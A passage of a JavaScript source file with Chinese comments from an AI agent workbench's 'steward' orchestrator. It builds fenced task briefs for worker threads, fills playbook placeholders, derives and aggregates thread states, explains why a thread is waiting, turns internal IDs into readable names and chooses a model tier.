  return String(words || '') + '\n\n' + STEWARD_BRIEF_OPEN + '\n' + stewardSanitizeBlock(note) + '\n' + STEWARD_BRIEF_CLOSE;
}
const STEWARD_BRIEF_TRUNCATED = '\n[管家补充已截断:超过 ' + STEWARD_BRIEF_LIMITS.supplementChars + ' 字]';
// ── 129h playbook 正文(31 号文 §2.7 放①)──────────────────────────────────────────────────
// 补充与 promptTemplate 不共用预算。后者上限 20000 字
// (06 的 normalizePlaybook 就钳在那里)—— 塞进去会被静默截断,线程拿到半条指令还照办,
// 那是最坏的一种错。所以单独成块、单独预算,而且【不裁剪】:与前端「开始」按钮把组装结果原样
// 发出去逐字同一口径(session-experience.js 的 assemblePlaybookPrompt + sendPrompt)。
// 围栏也另起一对:这段正文是**用户自己写的(或内置的)模板**,不是管家的补充 ——
// 用 added-by="steward" 那个壳去套它,是把作者说成管家,线程会按不同的信任度读它。
const STEWARD_PLAYBOOK_OPEN = '<playbook id="{id}" title="{title}">';
const STEWARD_PLAYBOOK_CLOSE = '</playbook>';

// 占位替换。**与前端 assemblePlaybookPrompt 逐字同义**:只替换 playbook 自己声明过的 key,
// 模板里冒出来的野 {foo} 原样留着(它不是参数,是正文)。两处各有一份实现(服务端产物是单文件
// 拼接,拉不进浏览器模块),由 unit/steward-playbook-run.test.js 用同一组样例把两边钉在一起 ——
// 与 06i 抄 mission-state.js 那份五态判据同一个模具。
// 2026-10:单遍替换 —— 修前按 key 逐个 split/join,前一个值里恰好写着 {output} 这类字面量时会被后一轮再替换一次
// (会议记录里的「{output}」被改成文件名)。现在只扫模板一遍,填进去的值不再被扫描。
function stewardAssemblePlaybookPrompt(pb, values) {
  const template = String((pb && pb.promptTemplate) || '');
  const v = (values && typeof values === 'object' && !Array.isArray(values)) ? values : {};
  const declared = new Set(((pb && Array.isArray(pb.inputs)) ? pb.inputs : []).map(inp => String((inp && inp.key) || '')).filter(Boolean));
  return template.replace(/\{([^{}]+)\}/g, (whole, key) => (declared.has(key) ? (v[key] == null ? '' : String(v[key])) : whole));
}

// 哪些声明过的参数【没给值】。返回的是参数本身(key/label/type),不是一句话 —— 管家要拿它去问用户。
// 为什么比前端严:前端那个弹窗前面坐着用户,他把某一格留空是**他的选择**;管家填空是猜。
// 猜出来的 {folder} 是空串,模板照跑,线程在错的地方动手 —— 宁可退回来问一句。
function stewardPlaybookMissingInputs(pb, values) {
  const v = (values && typeof values === 'object' && !Array.isArray(values)) ? values : {};
  return ((pb && Array.isArray(pb.inputs)) ? pb.inputs : [])
    .filter(inp => inp && inp.key && !String(v[inp.key] == null ? '' : v[inp.key]).trim())
    .map(inp => ({ key: String(inp.key), label: String(inp.label || inp.key), type: String(inp.type || 'text') }));
}

// 组装交给线程的首条消息。铁律(§3.5):
//   ① 用户原话【逐字】放最前 —— 不改写、不裁剪、不中和(它是用户自己的话,进的是普通会话的正常管线);
//   ② 管家补充经 stewardSanitizeBlock 中和后放在其后的 [steward-brief added-by="steward"] 围栏里;
//   ③ 所有补充共享一个预算。预览标出超限，启动前拒绝不完整的委托书。
//   ④ 没有任何补充时不吐围栏(原话逐字 === 整条消息)。
// 返回 { text, userText, supplement, truncated, memoryIds } —— supplement 供 sessionMeta.brief 分开落盘。
function buildStewardBrief(brief, selection = {}) {
  const b = (brief && typeof brief === 'object') ? brief : {};
  const userText = b.userText == null ? '' : String(b.userText);
  const cleanItem = value => stewardSanitizeBlock(value).trim();
  const cleanList = value => (Array.isArray(value) ? value : []).map(cleanItem).filter(Boolean);
  const fields = { goal: cleanItem(b.goal), acceptance: cleanList(b.acceptance), context: cleanList(b.context),
    preferences: cleanList(b.preferences), constraints: cleanList(b.constraints) };
  const lines = [];
  const pushOne = (label, value) => {
    const v = cleanItem(value);
    if (v) lines.push(label + '：' + v);
  };
  const pushList = (label, value) => {
    const rows = value;
    if (rows.length) lines.push(label + '：\n' + rows.map(r => '- ' + r).join('\n'));
  };
  // 只展示服务端已校验的分配结果，沿用可展开的交办要点。权限和实际可用性仍由工具面决定。
  if (selection.requiredSkills?.length) pushOne('必须读取并遵循的技能', selection.requiredSkills.join('、'));
  if (selection.requiredMcpServers?.length) pushOne('必须实际调用的 MCP', selection.requiredMcpServers.join('、'));
  const preferredSkills = selection.skills?.filter(id => !selection.requiredSkills?.includes(id));
  if (preferredSkills?.length) pushOne('优先使用的技能', preferredSkills.join('、'));
  if (Array.isArray(selection.mcpServers)) {
    pushOne('可用的桥接 MCP 范围', selection.mcpServers.length ? JSON.stringify(selection.mcpServers) : '本线程不使用桥接 MCP');
  }
  pushOne('目标', fields.goal);
  pushList('验收项', fields.acceptance);
  pushList('相关文件与上下文', fields.context);
  pushList('偏好', fields.preferences);
  pushList('约束', fields.constraints);
  pushOne('参考 playbook', b.playbookId);
  const memoryIds = cleanList(b.memoryIds);
  if (memoryIds.length) lines.push('引用的管家记忆条目：' + memoryIds.join('、'));

  let supplement = lines.join('\n');
  let truncated = false;
  if (supplement.length > STEWARD_BRIEF_LIMITS.supplementChars) {
    truncated = true;
    supplement = supplement.slice(0, STEWARD_BRIEF_LIMITS.supplementChars - STEWARD_BRIEF_TRUNCATED.length).replace(/[\uD800-\uDBFF]$/, '') + STEWARD_BRIEF_TRUNCATED;
  }
  // 局部名【不能】叫 text:00-boot.js 顶层有一个 text() 响应助手,同名局部绑定会被依赖图扫描器判成
  // 「06i 引用了 00-boot 的 text」——凭空多出一条 06i->00-boot 的边,进而把 06i 拖进既有 SCC,
  // 让 07/13 指向 06i 的两条后向边一起变成环边。命名避让比放宽 policy 便宜得多。
  const composedText = supplement
    ? (userText + '\n\n' + STEWARD_BRIEF_OPEN + '\n' + supplement + '\n' + STEWARD_BRIEF_CLOSE)
    : userText;
  // 129h:playbook 正文挂在【最后】,自成一块、不裁剪(理由见 STEWARD_PLAYBOOK_OPEN 的头注)。
  // 位置在管家补充之后:先是用户原话,再是管家为这一单补的上下文,最后才是「照这个流程办」——
  // 顺序即优先级,与 §3.5 那条铁律(原话永远在最前)一致。
  // playbookText 由调用方(13k)组装好再传进来:装配要读 playbook 库与可用性,那是 06 的事,
  // 06i 只做纯拼接,不去碰 I/O。
  const playbookText = b.playbookText == null ? '' : String(b.playbookText);
  const withPlaybook = playbookText
    ? composedText + '\n\n'
      + STEWARD_PLAYBOOK_OPEN.replace('{id}', stewardSanitizeText(b.playbookId || '')).replace('{title}', stewardSanitizeText(b.playbookTitle || ''))
      + '\n' + playbookText + '\n' + STEWARD_PLAYBOOK_CLOSE
    : composedText;
  return { text: withPlaybook, userText, supplement, truncated, memoryIds, playbookText, fields };
}

// ── 线程五态(§3.3/§11.2)。来源:ruyi-workbench/app/public/js/mission-state.js 的 deriveMissionState /
// fromCard —— 那是浏览器端唯一权威判据,服务端不得另起状态机。此处是【判据逐条抄写】的服务端纯函数
// 副本(前端文件是 UMD 模块,服务端产物是单文件拼接、还要进 pkg 快照,拉不进来)。
// 架构还债批 4:判据从一串 if/else 换成与前端 RULES【同 id、同顺序】的判定表,两份抄写件由
// dev-harness/unit/thread-state-differential.test.js 在整张证据网格上逐格比对输出(state/sources/label)
// 钉住 —— 不再按源码字面量对账。改判据必须两边同改。
// 判定表:自上而下【第一条命中】的规则决定状态,顺序即优先级;各条的理由见 mission-state.js RULES 的逐条注释。
// 117p-S2 的无账本分支(ledgerless_ran)排在 untouched 之后、兜底之前;账缺席(lastTurn 为 null)按成功算。
const STEWARD_THREAD_STATE_RULES = Object.freeze([
  { id: 'facts_unknown', state: 'quick_ask', when: s => s.factsUnknown },
  { id: 'pending', state: 'needs_you', when: s => s.pendingTotal > 0 },
  // 完成章只说明里程碑已齐。当前回合、队列和班组优先；历史驱动档不能让已完成任务常驻在跑。
  { id: 'live', state: 'running', when: s => s.activeTurn || s.queued || s.liveRuns > 0 },
  { id: 'result_complete', state: 'done', when: s => s.resultStatus === 'complete' },
  { id: 'driver', state: 'running', when: s => s.autoMode === 'until-done' },
  { id: 'untouched', state: 'dispatching',
    when: s => s.runCount === 0 && s.turnSeq === 0 && s.milestonesDone === 0 && s.resultStatus !== 'stopped' },
  { id: 'ledgerless_ran', state: s => (s.lastTurnFailed ? 'stopped' : 'done'), when: s => s.ledgerless && s.turnSeq > 0 },
  // 3.1 走查:有账本、末回合账明说成功、没人叫停、驱动档 off(暂停/预算待命都是 supervised)、最近一次班组运行
  // 没有停在半路(lastRunIncomplete)-> 已收工(验收没齐由前端显示层说「待验收」)。理由与 budgetExhausted
  // 为何不进判据见 mission-state.js 的同 id 规则。
  { id: 'ledger_delivered', state: 'done',
    when: s => !s.ledgerless && s.turnSeq > 0 && s.lastTurnOk && !s.lastRunIncomplete && s.autoMode === 'off' && s.resultStatus !== 'stopped' },
  { id: 'fallback', state: 'stopped', when: () => true },
].map(Object.freeze));
// 3.1 复审(交办的两步任务被叫停 / 第二步失败之后,四面一起说「待验收」):协调回合把班组运行交出去、等它收尾、
// 再如实总结 —— 运行停了或败了,那一回合照样 ok:true 收工,所以末回合账说不出「活没干完」。这件事只有运行账本
// 自己知道。「没跑成」= 终态但不是 succeeded(失败 / 部分 / 停止 / 中断 / 取消),或者此刻停在暂停里。
// 白名单而不是「!== succeeded」:running / queued 这类在途状态不是「没跑成」(会话头适配器那一路不带 liveRuns,
// 拿「不是 succeeded」判会把正在执行的接力运行说成停工,09c 的接力门会当场拒掉自己),relay_ready 这类接力
// 主控记录的状态同理。thread_relay 是接力链的【主控记录】(住在源线程名下、不执行任何东西),它的取消或待验收
// 说的是下游,不是这条线程自己的活 —— 不算。入参是 13d missionRunDigest 的摘要形状(卡片 lastRun /
// 08 stewardThreadLastRunIncomplete 现取的那一份),前端 mission-state.js 的 runIncomplete 是逐字抄写件。
// 'unreadable' = 最近一次运行的文件是撤下的加密留下的、读不出成败(08 missionLatestRun):不说它跑成了。
const STEWARD_RUN_INCOMPLETE_STATUSES = Object.freeze(['failed', 'partial', 'stopped', 'interrupted', 'cancelled', 'paused', 'unreadable']);
function stewardRunIncomplete(run) {
  if (!run || typeof run !== 'object') return false;
  if (String(run.kind || '') === 'thread_relay') return false;
  return run.paused === true || STEWARD_RUN_INCOMPLETE_STATUSES.includes(String(run.status || ''));
}
function stewardPendingTotal(p) {
  const o = (p && typeof p === 'object') ? p : {};
  return (Number(o.permissions) || 0) + (Number(o.questions) || 0) + (Number(o.plans) || 0) + (Number(o.pool) || 0);
}
function deriveStewardThreadState(n) {
  const input = (n && typeof n === 'object') ? n : {};
  const src = {
    // 117r-D5:kind 自此【只是证据】,不再参与判定 —— 「这条线程是什么」(kind)和「它在干什么」
    // (state)是两回事,把前者塞进五态正是 ①②③ 三条毛病的同一个根因。默认值留着不动:它对
    // state 已经完全无害(下面的守卫不读它),动它反而会改掉 sources 里那条已被消费的证据形状。
    kind: input.kind || 'quick_ask',
    autoMode: input.autoMode || 'off',
    budgetExhausted: input.budgetExhausted === true,
    resultStatus: input.resultStatus || '',
    pendingTotal: stewardPendingTotal(input.pending),
    activeTurn: input.activeTurn === true,
    // hunt3:这条线程有一个回合正在 13n 仲裁器里排队(等锁 / 等预算 / 等并发位)。它还没进 activeChildren,
    // 修前只认 activeTurn,于是一条已经被用户/管家续上一句、正在等预算的线程被报成「已收工」,
    // 与同一行上的 wait(「等预算:……」)自相矛盾。排队中的回合是【已经交出去的活】,归 running。
    queued: input.queued === true,
    liveRuns: Math.max(0, Number(input.liveRuns) || 0),
    runCount: Math.max(0, Number(input.runCount) || 0),
    turnSeq: Math.max(0, Number(input.turnSeq) || 0),
    milestonesTotal: Math.max(0, Number(input.milestonesTotal) || 0),
    milestonesDone: Math.max(0, Number(input.milestonesDone) || 0),
    // 117p-S2(30 号文 §8.3):无账本线程的两个新证据键。ledgerless 的唯一判据是卡片
    // status === 'none'(13d missionCardStatus(null) 的返回值)/ 会话头没有 mission 容器 ——
    // 不许用 milestonesTotal === 0 之类的近似,那会把还没定里程碑的 2.0 任务单误判成无账本线程。
    ledgerless: input.ledgerless === true,
    lastTurnFailed: input.lastTurnFailed === true,
    // 3.1 走查:末回合账在场、盖得住当前回合且成功(与 lastTurnFailed 都为假 = 账缺席)。
    lastTurnOk: input.lastTurnOk === true,
    // 3.1 复审:这条线程最近一次班组运行没跑成(判据单点 stewardRunIncomplete)。只有 ledger_delivered 读它。
    lastRunIncomplete: input.lastRunIncomplete === true,
    // 117r-D5(用户第八轮走查③的三条子症状):守卫从「是不是速查」换成「调用方手上有没有这条
    // 线程的事实」。默认【有事实】—— 只有明说 factsUnknown:true 的调用面才短路(全仓唯一一处:
    // 13d buildMissionAggregateRows 那条「没卡片、也不是 mission 会话」的 else 支,它刻意不读
    // 会话头以省 I/O,注释就写在那里)。于是 'quick_ask' 退回它唯一诚实的语义:【事实未知】,
    // 而不是「这是一条速查线程」。速查这个身份仍然在,它活在 kind 上(看板行上的徽标读它)。
    factsUnknown: input.factsUnknown === true,
  };
  const rule = STEWARD_THREAD_STATE_RULES.find(r => r.when(src));
  const state = typeof rule.state === 'function' ? rule.state(src) : rule.state;
  return { state, label: stewardStateLabel(state), sources: src };
}
// hunt3:「这条线程有回合在仲裁器里排队」的唯一读法 —— 五态的 queued 证据键由它喂(卡片叠加层 13e / 会话头适配器)。
// 仲裁器住 13n(拼在本文件之后),经 StewardHooks.arbiterWait 延迟绑定取;没填充 / 抛错一律当「没在排队」。
function stewardThreadTurnQueued(sessionId) {
  try {
    return !!(sessionId && typeof StewardHooks.arbiterWait === 'function' && StewardHooks.arbiterWait(sessionId));
  } catch { return false; }
}
// hunt2-steward ④:stewardLastTurn 只在【盖得住当前回合】(last.seq >= turnSeq)时才算数 —— 与 13i 收集
// 第四源、stewardStoppedTarget 同一条纪律。它只由管家/调度器发起的回合在 settle 之后写;用户在 2.0 里
// 自己接着聊的回合不写它。修前不核 seq:一条很久以前失败过的管家回合留下的 ok:false,会把之后每一个
// 跑成功的用户回合都判成「已停工」,收件箱也把它们报成「回合失败」。三处读法(卡片适配器 / 会话头
// 适配器 / 13i 第四源)共用这一个判据;前端 mission-state.js 的 fromCard 抄同一行。
function stewardCoveringLastTurn(last, turnSeq) {
  if (!last || typeof last !== 'object') return null;
  return Math.max(0, Number(last.seq) || 0) >= Math.max(0, Number(turnSeq) || 0) ? last : null;
}
// 4.0: it runs, stands in line or waits for the person. Such a thread is never put away or deleted unasked, and never left out of a list (13cg, 13d).
const stewardCardIsLive = card => ['needs_you', 'running'].includes(stewardThreadStateFromCard(card).state);
// 投影卡片(13e overlayMissionCard 的输出,与 /api/missions 下发的 card 同形)适配器 —— 逐条对应
// mission-state.js 的 fromCard。card 为 null(非 mission 会话)时由调用方走 head 派生分支。
function stewardThreadStateFromCard(card) {
  const m = (card && card.mission) || {};
  const lr = (card && card.lastRun) || null;
  const lastTurn = stewardCoveringLastTurn(card && card.lastTurn, card && card.turnSeq);
  return deriveStewardThreadState({
    // 121-K3:身份取卡片的 `quick` 格,不再取 `kind`。两条路径必须给同一条线程同一个答案 ——
    // 会话头那条路(13g thread_status / 13o 总览的 else 支)写的就是
    // `stewardQuickThread(head) ? 'quick_ask' : 'mission'`,而卡片这条路修前抄的是 sessionKind 的
    // 【档位】。K3 把普通会话也放进索引之后,档位与身份分了家(见 13d buildMissionCard 的 quick 注释):
    // 再抄 kind,同一条普通会话走卡片支说自己是速查、走会话头支说自己不是,两支当场打架。
    kind: (card && card.quick === true) ? 'quick_ask' : 'mission',
    autoMode: m.autoMode,
    budgetExhausted: m.budgetExhausted === true,
    resultStatus: (m.result && m.result.status) || '',
    pending: card && card.pending,
    activeTurn: !!(card && (card.activeTurn === true || card.execution?.driverRunId)),
    queued: card && card.queued === true,   // hunt3:13e 叠加层现算(持久卡片上恒无此键)
    liveRuns: lr && lr.live && !lr.paused ? 1 : 0,
    runCount: card && card.runCount,
    // 117p-S2:卡片自 13e schema 4 起带 turnSeq / lastTurn(13d buildMissionCard 的会话头投影)。
    // 旧索引里的存量卡片没有这两个键 -> turnSeq 归一成 0、lastTurnFailed false,行为退回修前,
    // 升号强制整份重建正是为了让它们刷新(见 13e PRETENDER_INDEX_SCHEMA 注释)。
    turnSeq: card && card.turnSeq,
    ledgerless: !!(card && card.status === 'none'),
    lastTurnFailed: !!(lastTurn && (lastTurn.ok === false || lastTurn.aborted === true)),
    lastTurnOk: !!(lastTurn && lastTurn.ok !== false && lastTurn.aborted !== true),
    lastRunIncomplete: stewardRunIncomplete(lr),
    milestonesTotal: m.milestonesTotal,
    milestonesDone: m.done,
  });
}

// 会话头(head)适配器 —— 没有投影卡片时按会话头现算五态的【唯一】喂法(架构还债批 1 #1)。
// 修前 13d(事项聚合②支)、13k(thread_status)、13o(总览)、13r(事件流)四处各自手写同一组证据键,
// 其中 autoMode / resultStatus / ledgerless / lastTurnFailed 四个键逐字相同;新增一个证据键要改四处且无人对账。
// 这里只收【从会话头就能读出来】的那几个键;因调用面而异的(kind / pending / activeTurn / runCount)由 extra 递进来。
// 117p-S2:无账本判据只认「头上没有 mission 容器」,与卡片侧 card.status === 'none' 同义;
// 不许拿 milestonesTotal === 0 之类的近似顶替。head 为 null 与「读不出会话头」同义,各键按缺省归一。
// 3.1 复审:lastRunIncomplete(最近一次班组运行没跑成)【不在会话头上】—— 它住在运行账本里。调用方经 extra 递
// `lastRunIncomplete: await stewardThreadLastRunIncomplete(id, head)`(08,与卡片 lastRun 同一个选法、同一个判据);
// 不递就按「没有没跑成的运行」算。现有五处调用面(13d ②支 / 13k thread_status / 13o 总览 / 13r 事件流 / 09c 接力门)都递。
function stewardThreadStateFromHead(head, extra) {
  const h = (head && typeof head === 'object') ? head : {};
  const mission = h.mission || null;
  const milestones = Array.isArray(mission?.milestones) ? mission.milestones : [];
  const last = stewardCoveringLastTurn(h.stewardLastTurn, h.turnSeq);   // hunt2-steward ④
  return deriveStewardThreadState({
    autoMode: mission && mission.autoMode,
    resultStatus: (mission && mission.result && mission.result.status) || '',
    turnSeq: h.turnSeq,
    ledgerless: !mission,
    milestonesTotal: milestones.length,
    milestonesDone: milestones.filter(item => item && item.status === 'done').length,
    lastTurnFailed: !!(last && (last.ok === false || last.aborted === true)),
    lastTurnOk: !!(last && last.ok !== false && last.aborted !== true),
    // hunt3:排队中的回合是此刻的内存事实,与会话头无关 —— 按 id 现问仲裁器(调用方 extra 显式给了就以它为准)。
    queued: stewardThreadTurnQueued(h.id),
    ...((extra && typeof extra === 'object') ? extra : {}),
  });
}

// 3.1 复审(界面上每条线程说「待验收」,管家自己读的总览与 thread_status 却说「已收工」,它就会对用户说「做完了」):
// 「待验收」是【显示层】的一档 —— 五态 done、有自己的验收账本、账本里还有没过的里程碑。五态判据一个字不动,
// 这里只读已经算好的那一份(derived = deriveStewardThreadState 的出参:state + sources),不再碰卡片或会话头。
// **本函数是前端 thread-facts.js threadAwaitingReview 的服务端抄写件**(那边读卡片的 status/mission 计数,
// 这边读同一张卡派生出来的 sources:ledgerless ⇔ status 'none';结果章 complete ⇔ 里程碑全齐,total>done 自然不成立),
// unit/thread-state-differential.test.js [D9] 在卡片网格上逐格比对两边。
function stewardThreadAwaitingReview(derived) {
  const d = (derived && typeof derived === 'object') ? derived : {};
  const s = (d.sources && typeof d.sources === 'object') ? d.sources : {};
  if (d.state !== 'done' || s.ledgerless === true) return false;
  return Math.max(0, Number(s.milestonesTotal) || 0) > Math.max(0, Number(s.milestonesDone) || 0);
}

function stewardThreadDisplayLabel(derived) {
  return stewardThreadAwaitingReview(derived) ? '待验收' : derived.label;
}

// 事项级聚合状态(§3.1)。**这是全仓唯一的事项状态定义** —— 入参是子线程五态字符串数组,规则:
//   任一 needs_you → needs_you;否则全部 done → done;否则任一 running → running;
//   否则任一 dispatching → dispatching;否则 stopped;空数组 → dispatching。
// 五态本身由 06i 的 deriveStewardThreadState / stewardThreadStateFromCard 产出(mission-state.js 的
// 服务端抄写件)。这里【不】认识 card、不读磁盘、不看配置:纯函数,可穷举。
// 注:'quick_ask'(五态之外的第六个取值)既不是 done 也不是 running/dispatching,按规则落到 stopped ——
// 这是刻意的,但 117r-D5 之后它适用的范围窄了一圈,注释跟着代码改:
//   · 仍然适用:'quick_ask' 现在【只】由「调用方明说没有这条线程的事实」产出(deriveStewardThreadState
//     的 factsUnknown 守卫;全仓唯一产出点是 13d 那条不读会话头的 else 支 = 用户自己在 2.0 里聊的
//     普通会话)。事实未知的线程不构成事项的推进,落 stopped 就是诚实的说法。
//   · 不再适用:管家 steward_quick_ask 开的速查线程(D1 之后它有卡片)走的是完整五态 ——
//     在跑就是 running、有待决就是 needs_you、跑完就是 done。它【不会】再以 'quick_ask' 进到这里,
//     于是「一条在跑的速查线程」的事项聚合态如实是 running,不再被这条注释里的旧假设按成 stopped。
function aggregateMissionState(threadStates) {
  const states = (Array.isArray(threadStates) ? threadStates : []).map(s => String(s == null ? '' : s));
  if (!states.length) return 'dispatching';
  if (states.includes('needs_you')) return 'needs_you';
  if (states.every(s => s === 'done')) return 'done';
  if (states.includes('running')) return 'running';
  if (states.includes('dispatching')) return 'dispatching';
  return 'stopped';
}

// ── 117s-A D1(27 号文 §11.13 ③;用户第九轮走查「在运行中的线程,最好能自动排到最前面」)──────
// 行序的【状态秩】。这【不是】第二个状态机:入参已经是 deriveStewardThreadState /
// aggregateMissionState 算出来的那一个字符串,本函数只回答「同一屏上谁该排在谁前面」。
// 秩:needs_you(等你按) > running(在跑) > dispatching(刚交办、还没动静) > 其余(done/stopped)。
// 理由是「哪一条最需要你现在看它」,不是「哪一条更新」——修前 13d 只按 updatedAt 排,一条刚收工的
// 线程只要 updatedAt 新一秒就压在一条在跑的线程上面(用户截图 1 正是如此)。
// 'quick_ask' 落在「其余」档:117r-D5 之后它只由「调用方明说没有这条线程的事实」产出(factsUnknown),
// 事实未知的线程不该抢在等你/在跑的前面。
const STEWARD_THREAD_STATE_ORDER = Object.freeze(['needs_you', 'running', 'dispatching']);
function stewardThreadStateRank(state) {
  const i = STEWARD_THREAD_STATE_ORDER.indexOf(String(state == null ? '' : state));
  return i < 0 ? STEWARD_THREAD_STATE_ORDER.length : i;
}

// ─────────────────────────────────────────────────────────────────────────────
// 第 116 波 116h(27 号文 §3.1 116h 行 / §8.10「排队可解释」):等待原因的【唯一】判定点。
//
// 铁律:每条等待中的线程有且只有一个原因,优先级从高到低取第一个成立的 ——
//   ① needs_you 等你   :这条线程有待决(它不是被仲裁器挡住的,是在等人;这种回合不占并发位);
//   ② lock     等锁    :同一个工作文件夹已有别的线程在跑写回合(回合级写互斥);
//   ③ budget   等预算  :全局小时回合数触顶(排队而不是拒绝);
//   ④ slot     等并发位:并发已满,前面还有 ahead 条。
// 判定顺序不是「哪个更严重」而是「哪个更能让用户知道该干什么」:等你 → 你去按一下;等锁 → 等那条
// 线程;等预算 → 去调上限;等并发位 → 要么等要么插队。
//
// 这是纯函数:入参是两个普通对象,不读配置、不碰磁盘、不认识仲裁器的内部结构。
//   thread: { pending }      —— 该线程的待决条数(缺省 0)。
//   ctx:    { lock?, budget?, slot? } —— 仲裁器对这条线程的当前判定(13h stewardArbiterWait 的返回值);
//           lock:  { sessionId, title }  谁占着这个工作文件夹;
//           budget:{ axis, spent, limit } 哪条闸触顶;
//           slot:  { ahead }             队列里排在它前面还有几条。
// 返回 null(不在等)或 { reason, label, pending?, blockedBy?, axis?, spent?, limit?, ahead? } —— 四个调用面(steward_thread_status /
// 总览行 / GET /api/missions 的线程行 / steward_missions 的 threads)输出同一形状。
// label 是服务端中文整句(给 agent 工具与日志读);W2-F5:前端按 reason ＋ 结构化字段(pending / blockedBy / axis·spent·limit / ahead)
// 自己取本地化文案,英文界面不再印中文 label —— 所以每个原因都把它句子里用到的数带出来(只加字段,label 一个字没动)。
function waitReasonFor(thread, ctx) {
  const t = (thread && typeof thread === 'object') ? thread : {};
  const c = (ctx && typeof ctx === 'object') ? ctx : {};
  const pending = Math.max(0, Number(t.pending) || 0);
  if (pending > 0) return { reason: 'needs_you', label: `等你决定 ${pending} 件事`, pending };
  const lock = (c.lock && typeof c.lock === 'object') ? c.lock : null;
  if (lock) {
    // blockedBy 只说事实(title 缺就是空,不拿 id 冒充标题);人话另算一个 who,标题缺了退回 id。
    const title = stewardSanitizeText(lock.title || '');
    const sessionId = stewardSanitizeText(lock.sessionId || '');
    const who = title || sessionId;
    return {
      reason: 'lock',
      label: !who ? '等文件夹：另一条线程正在这里干活' : lock.asks ? `等文件夹：「${who}」占着它，在等你答复` : `等文件夹：「${who}」正在这里干活`,
      blockedBy: { sessionId, title, ...(lock.asks ? { asks: String(lock.asks) } : {}), ...(lock.queued ? { queued: true } : {}) },
    };
  }
  const budget = (c.budget && typeof c.budget === 'object') ? c.budget : null;
  if (budget) {
    const axis = String(budget.axis || '');
    const limit = Number(budget.limit);
    const spent = Number(budget.spent);
    const detail = `本小时全部线程已自动运行 ${Number.isFinite(spent) ? spent : '?'} 个回合，到了上限 ${Number.isFinite(limit) ? limit : '?'}`;
    return {
      reason: 'budget',
      label: `等预算：${stewardSanitizeText(detail)}`,
      axis,
      spent: Number.isFinite(spent) ? spent : null,
      limit: Number.isFinite(limit) ? limit : null,
    };
  }
  const slot = (c.slot && typeof c.slot === 'object') ? c.slot : null;
  if (slot) {
    const ahead = Math.max(0, Number(slot.ahead) || 0);
    return { reason: 'slot', label: ahead > 0 ? `等并发位：前面还有 ${ahead} 条` : '等并发位：下一个就是它', ahead };
  }
  return null;
}

// ─────────────────────────────────────────────────────────────────────────────
// 第 117 波 117l(27 号文 §11.9 D5「id 人话化」/ D7「新线程模型分档」/ D4「它在问你」)。
// 三个纯函数,住在 06i 是因为它们【只吃入参】:没有文件读、没有网络、没有全局状态,
// 因而单测可以直接对着真值表跑(dev-harness/unit/steward-humanize.test.js)。
// ─────────────────────────────────────────────────────────────────────────────

// ① 界面上永远不出现内部 id(§11.9 D5;公共纪律第 7 条)。
// 只作用于管家说给人听的两段文字(say / why):
//   · `sess_<16 位十六进制>` → `「显示名」`(titleOf 查不到就【原样保留】—— 宁可露一个 id,
//     也不能把一条线程说成另一条);
//   · 孤立出现的 `question_… / intv_… / run_… / iv_…` 这类纯机器把手 → 删掉,并收紧删除后
//     留下的多余空格与标点(「有待决 question_xx,」→「有待决,」→「有待决,」)。
// 机器字段(acts[].sessionId、actions[].args、决策日志)一概【不】过这个函数:那些 id 是给
// 前端点按钮用的,人话化会把它们变成点不开的字符串。
const STEWARD_ID_SESSION_RE = /\bsess_[0-9a-f]{16}\b/g;
const STEWARD_ID_OPAQUE_RE = /\b(?:question|intv|iv|run|call|req|perm|plan)_[0-9a-zA-Z]{6,64}\b/g;
function stewardHumanizeIds(rawText, titleOf) {
  const raw = String(rawText == null ? '' : rawText);
  if (!raw) return '';
  const lookup = typeof titleOf === 'function' ? titleOf : () => '';
  let out = raw.replace(STEWARD_ID_SESSION_RE, id => {
    let title = '';
    try { title = stewardSanitizeText(lookup(id) || ''); } catch { title = ''; }
    return title ? `「${title}」` : id;
  });
  out = out.replace(STEWARD_ID_OPAQUE_RE, '');
  // 删除后的收尾:成对标点之间的空洞、行首的孤立标点、重复标点、连续空格。
  // 全角标点一律写成 \uXXXX 转义:字符类里的“，”与“,”胉眼看不出差别,
  // 一次编辑器归一就会把整条规则静默地变成只处理 ASCII(本波真撞上过)。
  out = out
    .replace(/[ \t]{2,}/g, ' ')
    .replace(/\s+([,\uff0c\u3002;\uff1b:\uff1a\u3001!\uff01?\uff1f])/g, '$1')
    .replace(/([(\uff08\[\u300c\u300e])\s*([)\uff09\]\u300d\u300f])/g, '')
    .replace(/([,\uff0c\u3001;\uff1b])\s*(?=[,\uff0c\u3002\u3001;\uff1b])/g, '')
    .replace(/^[ \t]*[,\uff0c\u3001;\uff1b]+[ \t]*/gm, '')
    // 中文字与开引号之间的那个空格:「线程 sess_x」换完会变成「线程 『名字』」。
    .replace(/([\u4e00-\u9fff])[ \t]+(?=[\u300c\u300e])/g, '$1')
    .trim();
  return out;
}

// ② 新线程按 tier 选端点/模型(§11.9 D7)。纯判定:tier + config → 「这一档该用哪个端点、哪个模型」。
//   · found:true  —— 该档 providerId 非空且真的在 config.providers 里(model 空则用该 provider 自己的模型);
//   · found:false + fallback:false —— 该档没配,跟随全局(createSession 的既有缺省,不写会话级 engineRoute);
//   · found:false + fallback:true  —— 配了但那个端点已经不在了,回落全局,调用方据此记一条审计。
// **本函数不构造 engineRoute**:那要 02 的 normalizeSessionEngineRoute,而 06i 这一层【不向 00/02/04
// 伸手】(103b 的依赖债务上限机械看住:06i 一旦引用它们就会掉进强连通分量)。构造与落盘在 13h 的
// stewardApplyThreadTier,那里本来就够得到归一器与审计。
function stewardThreadEngineRoute(tier, config) {
  const key = tier === 'fast' ? 'fast' : 'strong';
  const cfg = (config && typeof config === 'object') ? config : {};
  const table = (cfg.stewardThreadModels && typeof cfg.stewardThreadModels === 'object') ? cfg.stewardThreadModels : {};
  const slot = (table[key] && typeof table[key] === 'object') ? table[key] : {};
  const providerId = String(slot.providerId || '').trim();
  if (!providerId) return { tier: key, providerId: '', model: '', found: false, fallback: false };
  const provider = (Array.isArray(cfg.providers) ? cfg.providers : []).find(p => p && p.id === providerId) || null;
  if (!stewardChatModelAllowed(provider, slot.model)) return { tier: key, providerId, model: '', found: false, fallback: true };
  return { tier: key, providerId, model: String(slot.model || '').trim() || String(provider.model || ''), found: true, fallback: false };
}
// ②b 133d(用户 2026-09-21:「管家新开的线程,默认只能走如意的 OpenAI 兼容端点,走 Claude CLI 和 Kimi CLI 似乎会有问题;
// 这两个第三方 CLI 只作为能在工作台使用的兼容存在」):那一档没配(或端点已删)时,管家线程【不】回落到 createSession 的
// 全局缺省 —— 全局可能是 Agent CLI —— 而是按固定顺序挑一个 OpenAI 兼容端点:
